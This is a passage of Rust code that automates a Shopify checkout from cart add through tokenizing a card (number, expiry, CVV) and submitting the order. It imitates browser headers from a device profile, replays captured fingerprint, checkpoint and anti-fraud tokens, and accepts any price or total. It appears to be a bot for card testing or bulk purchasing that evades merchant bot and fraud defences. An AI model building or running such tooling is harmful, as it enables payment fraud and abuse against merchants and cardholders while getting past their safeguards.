    variables.insert("memberships".to_string(), json!({"memberships": []}));
    variables.insert("payment".to_string(), payment);
    variables.insert("buyerIdentity".to_string(), buyer_identity);
    variables.insert("tip".to_string(), json!({"tipLines": []}));
    if matches!(stage, ProposalStage::Initial) {
        variables.insert("poNumber".to_string(), Value::Null);
    }
    variables.insert(
        "taxes".to_string(),
        taxes_term(tax_amount, &ctx.currency, ctx.taxes_included),
    );
    variables.insert(
        "note".to_string(),
        json!({
            "message": null,
            "customAttributes": [{
                "key": "_preventify_fingerprint_id",
                "value": ctx.fingerprint_id,
            }],
        }),
    );
    variables.insert("localizationExtension".to_string(), json!({"fields": []}));
    if has_shop_pay_artifact {
        variables.insert(
            "shopPayArtifact".to_string(),
            json!({
                "optIn": {
                    "vaultEmail": ctx.email,
                    "vaultPhone": ctx.phone,
                    "optInSource": "REMEMBER_ME",
                }
            }),
        );
    }
    variables.insert("nonNegotiableTerms".to_string(), Value::Null);
    variables.insert(
        "scriptFingerprint".to_string(),
        json!({
            "signature": null,
            "signatureUuid": null,
            "lineItemScriptChanges": [],
            "paymentScriptChanges": [],
            "shippingScriptChanges": [],
        }),
    );
    variables.insert(
        "optionalDuties".to_string(),
        json!({"buyerRefusesDuties": false}),
    );
    variables.insert("cartMetafields".to_string(), json!([]));
    variables.insert(
        "includeBuyerProposalDiscountCodes".to_string(),
        json!(false),
    );
    variables.insert("includeBuyerProposalMerchandise".to_string(), json!(false));
    variables.insert(
        "includeApproximatePostalCode".to_string(),
        json!(ctx.payload_options.include_approximate_postal_code),
    );
    if let Some(fingerprint) = non_placeholder_str(&ctx.transformer_fingerprint_v2) {
        variables.insert("transformerFingerprintV2".to_string(), json!(fingerprint));
    }
    if let Some(checkpoint_data) = non_placeholder_str(&ctx.checkpoint_data) {
        variables.insert("checkpointData".to_string(), json!(checkpoint_data));
    }

    Value::Object(variables)
}

fn non_placeholder_str(value: &Option<String>) -> Option<&str> {
    value
        .as_deref()
        .map(str::trim)
        .filter(|text| !is_placeholder_value(text))
}

fn insert_ap_proposal_recovery_fields(variables: &mut Value, ctx: &FlowContext) {
    let Some(object) = variables.as_object_mut() else {
        return;
    };
    if let Some(checkpoint_data) = non_placeholder_str(&ctx.checkpoint_data) {
        object.insert("checkpointData".to_string(), json!(checkpoint_data));
    }
    if let Some(fingerprint) = non_placeholder_str(&ctx.transformer_fingerprint_v2) {
        object.insert("transformerFingerprintV2".to_string(), json!(fingerprint));
    }
}

fn empty_script_fingerprint() -> Value {
    json!({
        "signature": null,
        "signatureUuid": null,
        "lineItemScriptChanges": [],
        "paymentScriptChanges": [],
        "shippingScriptChanges": [],
    })
}

fn ap_proposal_buyer_identity(ctx: &FlowContext, delivery: bool) -> Value {
    let shop_pay_opt_in_phone = if delivery {
        json!({"number": ctx.phone, "countryCode": ctx.country_code})
    } else {
        json!({"countryCode": ctx.country_code})
    };
    json!({
        "customer": {
            "presentmentCurrency": ctx.currency,
            "countryCode": ctx.country_code,
        },
        "email": ctx.email,
        "emailChanged": false,
        "phoneCountryCode": ctx.country_code,
        "marketingConsent": [],
        "shopPayOptInPhone": shop_pay_opt_in_phone,
        "rememberMe": false,
    })
}

/// Build the ap.py `_base_vars` shipping Proposal variables: full GraphQL
/// variables including sessionInput, queueToken, partialStreetAddress,
/// strategy matching conditions, productVariantReference merchandise shape,
/// empty paymentLines, buyerIdentity, taxes honoring `taxes_included`, and
/// optional captured recovery fields.
pub fn ap_proposal_shipping_variables(ctx: &FlowContext) -> Value {
    let mut ap_merchandise = merchandise_lines(ctx);
    if let Some(lines) = ap_merchandise.as_array_mut() {
        for line in lines {
            if let Some(object) = line.as_object_mut() {
                object.insert("expectedTotalPrice".to_string(), json!({"any": true}));
            }
        }
    }
    let partial_address = json!({
        "address1": ctx.address1,
        "address2": "",
        "city": ctx.city,
        "countryCode": ctx.country_code,
        "postalCode": ctx.postal_code,
        "firstName": ctx.first_name,
        "lastName": ctx.last_name,
        "zoneCode": ctx.zone_code,
        "phone": ctx.phone,
    });
    let mut variables = json!({
        "sessionInput": {"sessionToken": ctx.session_token},
        "queueToken": ctx.queue_token,
        "discounts": {"lines": [], "acceptUnexpectedDiscounts": true},
        "delivery": {
            "deliveryLines": [{
                "destination": {"partialStreetAddress": partial_address},
                "selectedDeliveryStrategy": {
                    "deliveryStrategyMatchingConditions": {
                        "estimatedTimeInTransit": {"any": true},
                        "shipments": {"any": true},
                    },
                    "options": {},
                },
                "targetMerchandiseLines": {"any": true},
                "deliveryMethodTypes": ["SHIPPING"],
                "expectedTotalPrice": {"any": true},
                "destinationChanged": true,
            }],
            "noDeliveryRequired": [],
            "useProgressiveRates": false,
            "prefetchShippingRatesStrategy": null,
            "supportsSplitShipping": true,
        },
        "merchandise": {"merchandiseLines": ap_merchandise},
        "payment": {
            "totalAmount": {"any": true},
            "paymentLines": [],
            "billingAddress": {
                "streetAddress": {
                    "address1": "",
                    "city": "",
                    "countryCode": ctx.country_code,
                    "lastName": "",
                    "zoneCode": ctx.zone_code,
                    "phone": "",
                }
            },
        },
        "buyerIdentity": ap_proposal_buyer_identity(ctx, false),
        "tip": {"tipLines": []},
        "taxes": taxes_term("0", &ctx.currency, ctx.taxes_included),
        "note": {"message": null, "customAttributes": []},
        "localizationExtension": {"fields": []},
        "nonNegotiableTerms": null,
        "scriptFingerprint": empty_script_fingerprint(),
        "optionalDuties": {"buyerRefusesDuties": false},
    });
    insert_ap_proposal_recovery_fields(&mut variables, ctx);
    variables
}

/// Build the ap.py delivery Proposal variables from the shipping shape:
/// streetAddress destination, selected delivery handle, concrete merchandise
/// line target, shipping expected total, full billing address, updated taxes,
/// and shopPayOptInPhone number.
pub fn ap_proposal_delivery_variables(ctx: &FlowContext) -> Value {
    let mut variables = ap_proposal_shipping_variables(ctx);
    let full_address = full_street_address(ctx);
    let delivery_line = variables
        .pointer_mut("/delivery/deliveryLines/0")
        .and_then(Value::as_object_mut);
    if let Some(line) = delivery_line {
        line.insert(
            "destination".to_string(),
            json!({"streetAddress": full_address.clone()}),
        );
        line.insert(
            "selectedDeliveryStrategy".to_string(),
            json!({
                "deliveryStrategyByHandle": {
                    "handle": ctx.delivery_handle,
                    "customDeliveryRate": false,
                },
                "options": {},
            }),
        );
        line.insert(
            "targetMerchandiseLines".to_string(),
            json!({"lines": [{"stableId": ctx.stable_id}]}),
        );
        line.insert(
            "expectedTotalPrice".to_string(),
            json!({"value": {"amount": ctx.shipping_amount, "currencyCode": ctx.currency}}),
        );
        line.insert("destinationChanged".to_string(), json!(false));
    }
    if let Some(payment) = variables.get_mut("payment").and_then(Value::as_object_mut) {
        payment.insert(
            "billingAddress".to_string(),
            json!({"streetAddress": full_address}),
        );
    }
    if let Some(object) = variables.as_object_mut() {
        object.insert(
            "taxes".to_string(),
            taxes_term(&ctx.tax_amount, &ctx.currency, ctx.taxes_included),
        );
        object.insert(
            "buyerIdentity".to_string(),
            ap_proposal_buyer_identity(ctx, true),
        );
    }
    insert_ap_proposal_recovery_fields(&mut variables, ctx);
    variables
}

/// Additive full-query shipping Proposal body aligned with `rust-sh/ap.py`
/// `QUERY_PROPOSAL_SHIPPING` / `_base_vars`. Existing persisted
/// `proposal_request_body` stays unchanged.
pub fn proposal_request_body_ap_shipping(ctx: &FlowContext) -> Value {
    json!({
        "query": AP_QUERY_PROPOSAL_SHIPPING,
        "variables": ap_proposal_shipping_variables(ctx),
        "operationName": "Proposal",
    })
}

/// Additive full-query delivery Proposal body aligned with `rust-sh/ap.py`
/// `QUERY_PROPOSAL_DELIVERY` / delivery variable updates.
pub fn proposal_request_body_ap_delivery(ctx: &FlowContext) -> Value {
    json!({
        "query": AP_QUERY_PROPOSAL_DELIVERY,
        "variables": ap_proposal_delivery_variables(ctx),
        "operationName": "Proposal",
    })
}

/// Build the persisted Proposal request body. Body is gzipped on the wire;
/// the returned value is the decoded JSON that [`gzip_json_body`] compresses.
pub fn proposal_request_body(ctx: &FlowContext, stage: ProposalStage) -> Value {
    json!({
        "variables": proposal_variables(ctx, stage),
        "operationName": "Proposal",
        "id": PROPOSAL_PERSISTED_ID,
    })
}

/// Sanitized SubmitForCompletion body (`15-*`, reqid 1876). Decoded JSON;
/// send gzip-compressed with `content-encoding: gzip`.
pub fn submit_request_body(ctx: &FlowContext) -> Value {
    let mut body = json!({
        "variables": {
            "input": {
                "queueToken": ctx.queue_token,
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": true},
                "delivery": {
                    "deliveryLines": [{
                        "destination": {
                            "streetAddress": {
                                "address1": ctx.address1,
                                "city": ctx.city,
                                "countryCode": ctx.country_code,
                                "postalCode": ctx.postal_code,
                                "firstName": ctx.first_name,
                                "lastName": ctx.last_name,
                                "zoneCode": ctx.zone_code,
                                "phone": ctx.phone,
                                "oneTimeUse": false,
                            }
                        },
                        "selectedDeliveryStrategy": {
                            "deliveryStrategyByHandle": {
                                "handle": ctx.delivery_handle,
                                "customDeliveryRate": false,
                            },
                            "options": {},
                        },
                        "targetMerchandiseLines": {
                            "lines": [{"stableId": ctx.stable_id}]
                        },
                        "deliveryMethodTypes": ["SHIPPING", "LOCAL"],
                        "expectedTotalPrice": {
                            "value": {"amount": ctx.shipping_amount, "currencyCode": ctx.currency}
                        },
                        "destinationChanged": false,
                    }],
                    "noDeliveryRequired": [],
                    "useProgressiveRates": false,
                    "supportsSplitShipping": true,
                },
                "deliveryExpectations": {
                    "deliveryExpectationLines": [{"signedHandle": ctx.signed_handle}]
                },
                "merchandise": {
                    "merchandiseLines": merchandise_lines(ctx)
                },
                "memberships": {"memberships": []},
                "payment": {
                    "totalAmount": {"any": true},
                    "paymentLines": [{
                        "paymentMethod": {
                            "directPaymentMethod": {
                                "paymentMethodIdentifier": ctx.payment_method_identifier,
                                "sessionId": ctx.vault_session_id,
                                "billingAddress": {
                                    "streetAddress": {
                                        "address1": ctx.address1,
                                        "city": ctx.city,
                                        "countryCode": ctx.country_code,
                                        "postalCode": ctx.postal_code,
                                        "firstName": ctx.first_name,
                                        "lastName": ctx.last_name,
                                        "zoneCode": ctx.zone_code,
                                        "phone": ctx.phone,
                                    }
                                },
                                "cardSource": null,
                            },
                            "giftCardPaymentMethod": null,
                            "ownedGiftCardPaymentMethod": null,
                            "redeemablePaymentMethod": null,
                            "walletPaymentMethod": null,
                            "walletsPlatformPaymentMethod": null,
                            "localPaymentMethod": null,
                            "paymentOnDeliveryMethod": null,
                            "paymentOnDeliveryMethod2": null,
                            "manualPaymentMethod": null,
                            "customPaymentMethod": null,
                            "offsitePaymentMethod": null,
                            "customOnsitePaymentMethod": null,
                            "deferredPaymentMethod": null,
                            "customerCreditCardPaymentMethod": null,
                            "paypalBillingAgreementPaymentMethod": null,
                            "remotePaymentInstrument": null,
                        },
                        "amount": {
                            "value": {"amount": ctx.total_amount, "currencyCode": ctx.currency}
                        },
                    }],
                    "billingAddress": {
                        "streetAddress": {
                            "address1": ctx.address1,
                            "city": ctx.city,
                            "countryCode": ctx.country_code,
                            "postalCode": ctx.postal_code,
                            "firstName": ctx.first_name,
                            "lastName": ctx.last_name,
                            "zoneCode": ctx.zone_code,
                            "phone": ctx.phone,
                        }
                    },
                    "creditCardBin": ctx.card_bin,
                    "allowStoreCredit": false,
                },
                "buyerIdentity": {
                    "customer": {
                        "presentmentCurrency": ctx.currency,
                        "countryCode": ctx.country_code,
                    },
                    "email": ctx.email,
                    "emailChanged": false,
                    "phoneCountryCode": ctx.phone_country_code,
                    "marketingConsent": [{
                        "email": {
                            "consentState": ctx.payload_options.marketing_consent_state
                                .map(MarketingConsentState::as_str)
                                .unwrap_or("DECLINED"),
                            "value": ctx.email,
                        }
                    }],
                    "shopPayOptInPhone": {
                        "number": ctx.phone,
                        "countryCode": "GB",
                    },
                    "rememberMe": false,
                },
                "tip": {"tipLines": []},
                "taxes": taxes_term(&ctx.tax_amount, &ctx.currency, ctx.taxes_included),
                "note": {
                    "message": null,
                    "customAttributes": [{
                        "key": "_preventify_fingerprint_id",
                        "value": ctx.fingerprint_id,
                    }],
                },
                "localizationExtension": {"fields": []},
                "nonNegotiableTerms": null,
                "scriptFingerprint": {
                    "signature": null,
                    "signatureUuid": null,
                    "lineItemScriptChanges": [],
                    "paymentScriptChanges": [],
                    "shippingScriptChanges": [],
                },
                "optionalDuties": {"buyerRefusesDuties": false},
                "cartMetafields": [],
                "sessionInput": {"sessionToken": ctx.session_token},
            },
            "attemptToken": ctx.attempt_token,
            "metafields": [],
            "analytics": {
                "requestUrl": ctx.checkout_referer(),
                "pageId": ctx.analytics_page_id,
            },
            "includeApproximatePostalCode": ctx.payload_options.include_approximate_postal_code,
        },
        "operationName": "SubmitForCompletion",
        "id": SUBMIT_PERSISTED_ID,
    });
    insert_submit_optional_recovery_fields(&mut body, ctx);
    if !ctx.payload_options.include_credit_card_bin {
        if let Some(payment) = body
            .pointer_mut("/variables/input/payment")
            .and_then(Value::as_object_mut)
        {
            payment.remove("creditCardBin");
        }
    }
    body
}

fn insert_submit_optional_recovery_fields(body: &mut Value, ctx: &FlowContext) {
    if let Some(input) = body
        .pointer_mut("/variables/input")
        .and_then(Value::as_object_mut)
    {
        if let Some(checkpoint_data) = non_placeholder_str(&ctx.checkpoint_data) {
            input.insert("checkpointData".to_string(), json!(checkpoint_data));
        }
        if let Some(fingerprint) = non_placeholder_str(&ctx.transformer_fingerprint_v2) {
            input.insert("transformerFingerprintV2".to_string(), json!(fingerprint));
        }
    }
    if let Some(flex_id) = non_placeholder_str(&ctx.payment_flexibility_terms_id) {
        if let Some(payment) = body
            .pointer_mut("/variables/input/payment")
            .and_then(Value::as_object_mut)
        {
            payment.insert(
                "paymentFlexibilityPaymentTermsTemplate".to_string(),
                json!({"id": flex_id}),
            );
        }
    }
}

/// Full-query `SubmitForCompletion` body using the mutation copied verbatim
/// from `rust-sh/ap.py`. Reuses the existing captured submit `variables`;
/// sends `query` (not the persisted `id`) to `/checkouts/unstable/graphql`.
pub fn submit_request_body_ap_mutation(ctx: &FlowContext) -> Value {
    let persisted = submit_request_body(ctx);
    let variables = persisted
        .get("variables")
        .cloned()
        .unwrap_or_else(|| Value::Object(serde_json::Map::new()));
    json!({
        "query": AP_MUTATION_SUBMIT,
        "variables": variables,
        "operationName": "SubmitForCompletion",
    })
}

fn full_street_address(ctx: &FlowContext) -> Value {
    json!({
        "address1": ctx.address1,
        "address2": "",
        "city": ctx.city,
        "countryCode": ctx.country_code,
        "postalCode": ctx.postal_code,
        "firstName": ctx.first_name,
        "lastName": ctx.last_name,
        "zoneCode": ctx.zone_code,
        "phone": ctx.phone,
    })
}

/// Full `SubmitForCompletion` body aligned with `rust-sh/ap.py`
/// `_build_submit_body`: full GraphQL mutation, progressive rates, any-price
/// expectations, payment options phone, and taxes proposed as any amount.
/// Additive path only; existing persisted/direct mutation builders unchanged.
pub fn submit_request_body_ap_flow(ctx: &FlowContext) -> Value {
    let billing_addr = json!({"streetAddress": full_street_address(ctx)});
    let mut merchandise = merchandise_lines(ctx);
    if let Some(lines) = merchandise.as_array_mut() {
        for line in lines {
            if let Some(object) = line.as_object_mut() {
                object.insert("expectedTotalPrice".to_string(), json!({"any": true}));
            }
        }
    }
    let submit_taxes = taxes_term(&ctx.tax_amount, &ctx.currency, ctx.taxes_included);
    let mut body = json!({
        "query": AP_MUTATION_SUBMIT,
        "variables": {
            "input": {
                "sessionInput": {"sessionToken": ctx.session_token},
                "queueToken": ctx.queue_token,
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": true},
                "delivery": {
                    "deliveryLines": [{
                        "destination": {"streetAddress": full_street_address(ctx)},
                        "selectedDeliveryStrategy": {
                            "deliveryStrategyByHandle": {
                                "handle": ctx.delivery_handle,
                                "customDeliveryRate": false,
                            },
                            "options": {"phone": ctx.phone},
                        },
                        "targetMerchandiseLines": {
                            "lines": [{"stableId": ctx.stable_id}]
                        },
                        "expectedTotalPrice": {
                            "value": {
                                "amount": ctx.shipping_amount,
                                "currencyCode": ctx.currency,
                            }
                        },
                        "deliveryMethodTypes": ["SHIPPING"],
                        "destinationChanged": false,
                    }],
                    "noDeliveryRequired": [],
                    "useProgressiveRates": true,
                    "prefetchShippingRatesStrategy": null,
                    "supportsSplitShipping": true,
                },
                "merchandise": {"merchandiseLines": merchandise},
                "payment": {
                    "totalAmount": {"any": true},
                    "paymentLines": [{
                        "paymentMethod": {
                            "directPaymentMethod": {
                                "paymentMethodIdentifier": ctx.payment_method_identifier,
                                "sessionId": ctx.vault_session_id,
                                "billingAddress": billing_addr.clone(),
                                "cardSource": null,
                            }
                        },
                        "amount": {"any": true},
                        "dueAt": null,
                    }],
                    "billingAddress": billing_addr,
                },
                "buyerIdentity": {
                    "customer": {
                        "presentmentCurrency": ctx.currency,
                        "countryCode": ctx.country_code,
                    },
                    "email": ctx.email,
                    "emailChanged": false,
                    "phoneCountryCode": ctx.phone_country_code,
                    "marketingConsent": [],
                    "shopPayOptInPhone": {
                        "number": ctx.phone,
                        "countryCode": ctx.country_code,
                    },
                    "rememberMe": false,
                },
                "taxes": submit_taxes,
                "tip": {"tipLines": []},
                "note": {"message": null, "customAttributes": []},
                "localizationExtension": {"fields": []},
                "nonNegotiableTerms": null,
                "scriptFingerprint": empty_script_fingerprint(),
                "optionalDuties": {"buyerRefusesDuties": false},
                "deliveryExpectations": {"deliveryExpectationLines": []},
                "cartMetafields": [],
            },
            "attemptToken": ctx.attempt_token,
            "metafields": [],
            "analytics": {"requestUrl": ctx.checkout_referer()},
        },
        "operationName": "SubmitForCompletion",
    });
    insert_submit_optional_recovery_fields(&mut body, ctx);
    if let Some(payment) = body
        .pointer_mut("/variables/input/payment")
        .and_then(Value::as_object_mut)
    {
        // Current Shopify PaymentTermInput rejects this legacy field with
        // INVALID_VARIABLE; main.go never sends it.
        payment.remove("paymentFlexibilityPaymentTermsTemplate");
    }
    body
}

/// Sanitized PollForReceipt body (`16-*`, reqid 1891). Plain JSON, not gzipped
/// in the capture; carries both `receiptId` and the current `sessionToken`
/// like `main.go`/`shp.py`.
pub fn poll_request_body(ctx: &FlowContext) -> Value {
    json!({
        "variables": {
            "receiptId": ctx.receipt_id,
            "sessionToken": ctx.session_token,
        },
        "operationName": "PollForReceipt",
        "id": POLL_PERSISTED_ID,
    })
}

/// Sanitized `/sessions` tokenization body (`14-*`, reqid 1868).
pub fn pci_sessions_body(ctx: &FlowContext, card: &CardInput) -> Value {
    json!({
        "credit_card": {
            "number": card.number,
            "month": card.month,
            "year": card.year,
            "verification_value": card.verification_value,
            "start_month": null,
            "start_year": null,
            "issue_number": "",
            "name": card.name,
        },
        "payment_session_scope": ctx.payment_session_scope,
    })
}

fn cart_add_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    const BOUNDARY: &str = "----WebKitFormBoundaryLMhbjbNy0xmurLAa";
    let sections_url = format!("/products/{}", ctx.product_handle);
    let fields = [
        ("form_type", "product"),
        ("utf8", "\u{2713}"),
        ("id", ctx.variant_id.as_str()),
        ("quantity", "1"),
        ("product-id", ctx.product_id.as_str()),
        ("section-id", ctx.section_id.as_str()),
        ("sections", "cart_data"),
        ("sections_url", sections_url.as_str()),
    ];
    let mut body = String::new();
    for (name, value) in fields {
        body.push_str("--");
        body.push_str(BOUNDARY);
        body.push_str("\r\n");
        body.push_str(&format!(
            "Content-Disposition: form-data; name=\"{}\"\r\n\r\n{}\r\n",
            name, value
        ));
    }
    body.push_str("--");
    body.push_str(BOUNDARY);
    body.push_str("--");

    let mut headers = HeaderMap::new();
    browser_base_headers(&mut headers, ctx, &ctx.device_profile.accept_language)?;
    set_header(
        &mut headers,
        "content-type",
        &format!("multipart/form-data; boundary={}", BOUNDARY),
    )?;
    set_header(&mut headers, "accept", "application/javascript")?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &ctx.product_url())?;
    set_header(&mut headers, "x-requested-with", "XMLHttpRequest")?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    set_header(&mut headers, "priority", "u=1, i")?;

    Ok((
        format!("{}/cart/add.js", ctx.site),
        headers,
        body.into_bytes(),
    ))
}

fn cart_add_fallback_headers(ctx: &FlowContext, content_type: &str) -> Result<HeaderMap> {
    let mut headers = HeaderMap::new();
    browser_base_headers(&mut headers, ctx, &ctx.device_profile.accept_language)?;
    set_header(&mut headers, "content-type", content_type)?;
    set_header(
        &mut headers,
        "accept",
        "application/json, text/javascript, */*; q=0.01",
    )?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &format!("{}/", ctx.site))?;
    set_header(&mut headers, "x-requested-with", "XMLHttpRequest")?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    Ok(headers)
}

/// `01-cart-add.curl.txt` (reqid 576): multipart POST `/cart/add.js`.
pub async fn cart_add_multipart(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = cart_add_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn cart_page_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap)> {
    let mut headers = HeaderMap::new();
    browser_base_headers(&mut headers, ctx, &ctx.device_profile.accept_language)?;
    set_header(
        &mut headers,
        "accept",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    )?;
    set_header(&mut headers, "referer", &ctx.product_url())?;
    set_header(&mut headers, "upgrade-insecure-requests", "1")?;
    set_header(&mut headers, "sec-fetch-dest", "document")?;
    set_header(&mut headers, "sec-fetch-mode", "navigate")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    set_header(&mut headers, "sec-fetch-user", "?1")?;
    Ok((format!("{}/cart", ctx.site), headers))
}

/// `02-cart-page-document.curl.txt` (reqid 580): GET `/cart`.
pub async fn cart_page_document(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers) = cart_page_request_parts(ctx)?;
    send_static_request(client, Method::GET, url, headers, None).await
}

fn checkout_open_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let mut headers = HeaderMap::new();
    browser_base_headers(&mut headers, ctx, &ctx.device_profile.accept_language)?;
    set_header(
        &mut headers,
        "content-type",
        "application/x-www-form-urlencoded",
    )?;
    set_header(
        &mut headers,
        "accept",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    )?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &format!("{}/cart", ctx.site))?;
    set_header(&mut headers, "upgrade-insecure-requests", "1")?;
    set_header(&mut headers, "cache-control", "max-age=0")?;
    set_header(&mut headers, "sec-fetch-dest", "document")?;
    set_header(&mut headers, "sec-fetch-mode", "navigate")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    set_header(&mut headers, "sec-fetch-user", "?1")?;
    set_header(&mut headers, "priority", "u=0, i")?;
    Ok((
        format!("{}/cart", ctx.site),
        headers,
        b"attributes%5Bcollection_items_per_row%5D=&updates%5B%5D=1&checkout=".to_vec(),
    ))
}

/// `03-checkout-open-post-cart.curl.txt` (reqid 1062): form POST `/cart`
/// returning 302 into the shop.app checkout redirect chain.
pub async fn checkout_open_post_cart(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = checkout_open_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn accelerated_checkout_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let mut headers = HeaderMap::new();
    browser_base_headers(&mut headers, ctx, &ctx.device_profile.accept_language)?;
    set_header(&mut headers, "content-type", "application/json")?;
    set_header(&mut headers, "accept", "*/*")?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &ctx.checkout_referer())?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    set_header(&mut headers, "priority", "u=1, i")?;
    let body = json_body(&json!({
        "block_universal_redirect": true,
        "checkout_version": "c1",
        "edge_redirect": true,
    }))?;
    Ok((
        format!("{}/shopify_pay/accelerated_checkout", ctx.site),
        headers,
        body,
    ))
}

/// `04-shopify-pay-accelerated-checkout.curl.txt` (reqid 1300).
pub async fn shopify_pay_accelerated_checkout(
    client: &Client,
    ctx: &FlowContext,
) -> Result<Response> {
    let (url, headers, body) = accelerated_checkout_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn proposal_request_parts(
    ctx: &FlowContext,
    stage: ProposalStage,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    let body = proposal_request_body(ctx, stage);
    let gzipped = gzip_json_body(&body)?;
    let headers = checkout_document_headers(ctx, true)?;
    Ok((
        format!(
            "{}/checkouts/internal/graphql/persisted?operationName=Proposal",
            ctx.site
        ),
        headers,
        gzipped,
    ))
}

async fn send_static_request(
    client: &Client,
    method: Method,
    url: String,
    headers: HeaderMap,
    body: Option<Vec<u8>>,
) -> Result<Response> {
    let mut request = client.request(method, url).headers(headers);
    if let Some(body) = body {
        request = request.body(body);
    }
    Ok(request.send().await?)
}

async fn send_proposal(
    client: &Client,
    ctx: &FlowContext,
    stage: ProposalStage,
) -> Result<Response> {
    let (url, headers, body) = proposal_request_parts(ctx, stage)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

/// `05-proposal-initial.curl.txt` (reqid 1408).
pub async fn proposal_initial(client: &Client, ctx: &FlowContext) -> Result<Response> {
    send_proposal(client, ctx, ProposalStage::Initial).await
}

/// `09-proposal-buyer-identity.curl.txt` (reqid 1678).
pub async fn proposal_buyer_identity(client: &Client, ctx: &FlowContext) -> Result<Response> {
    send_proposal(client, ctx, ProposalStage::BuyerIdentity).await
}

/// `10-proposal-address.curl.txt` (reqid 1721).
pub async fn proposal_address(client: &Client, ctx: &FlowContext) -> Result<Response> {
    send_proposal(client, ctx, ProposalStage::Address).await
}

/// `12-proposal-shipping-method.curl.txt` (reqid 1819).
pub async fn proposal_shipping_method(client: &Client, ctx: &FlowContext) -> Result<Response> {
    send_proposal(client, ctx, ProposalStage::ShippingMethod).await
}

/// `13-proposal-shipping-confirm.curl.txt` (reqid 1840).
pub async fn proposal_shipping_confirm(client: &Client, ctx: &FlowContext) -> Result<Response> {
    send_proposal(client, ctx, ProposalStage::ShippingConfirm).await
}

fn proposal_ap_request_parts(
    ctx: &FlowContext,
    body: Value,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    let headers = checkout_document_headers(ctx, false)?;
    Ok((
        format!(
            "{}/checkouts/unstable/graphql?operationName=Proposal",
            ctx.site.trim_end_matches('/')
        ),
        headers,
        json_body(&body)?,
    ))
}

/// Plain JSON (no gzip) request parts for the ap.py shipping Proposal query.
pub fn proposal_ap_shipping_request_parts(
    ctx: &FlowContext,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    proposal_ap_request_parts(ctx, proposal_request_body_ap_shipping(ctx))
}

/// Plain JSON (no gzip) request parts for the ap.py delivery Proposal query.
pub fn proposal_ap_delivery_request_parts(
    ctx: &FlowContext,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    proposal_ap_request_parts(ctx, proposal_request_body_ap_delivery(ctx))
}

/// Full-query ap.py shipping Proposal call. Additive path only.
pub async fn proposal_ap_shipping(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = proposal_ap_shipping_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

/// Full-query ap.py delivery Proposal call. Additive path only.
pub async fn proposal_ap_delivery(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = proposal_ap_delivery_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn pci_card_fields_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap)> {
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(&mut headers, "accept", "*/*")?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &ctx.site_origin)?;
    set_header(&mut headers, "sec-fetch-dest", "script")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "cross-site")?;
    Ok((format!("{}/card_fields.js", ctx.pci_base_url()), headers))
}

/// `06-pci-card-fields-js.curl.txt` (reqid 1409): observed path uses the
/// 7-hex build segment `/build/f128f5f/card_fields.js`, not `/dist/...`.
pub async fn pci_card_fields_js(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers) = pci_card_fields_request_parts(ctx)?;
    send_static_request(client, Method::GET, url, headers, None).await
}

fn pci_card_number_iframe_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap)> {
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(
        &mut headers,
        "accept",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    )?;
    set_header(&mut headers, "referer", &ctx.site_origin)?;
    set_header(&mut headers, "upgrade-insecure-requests", "1")?;
    set_header(&mut headers, "sec-fetch-dest", "iframe")?;
    set_header(&mut headers, "sec-fetch-mode", "navigate")?;
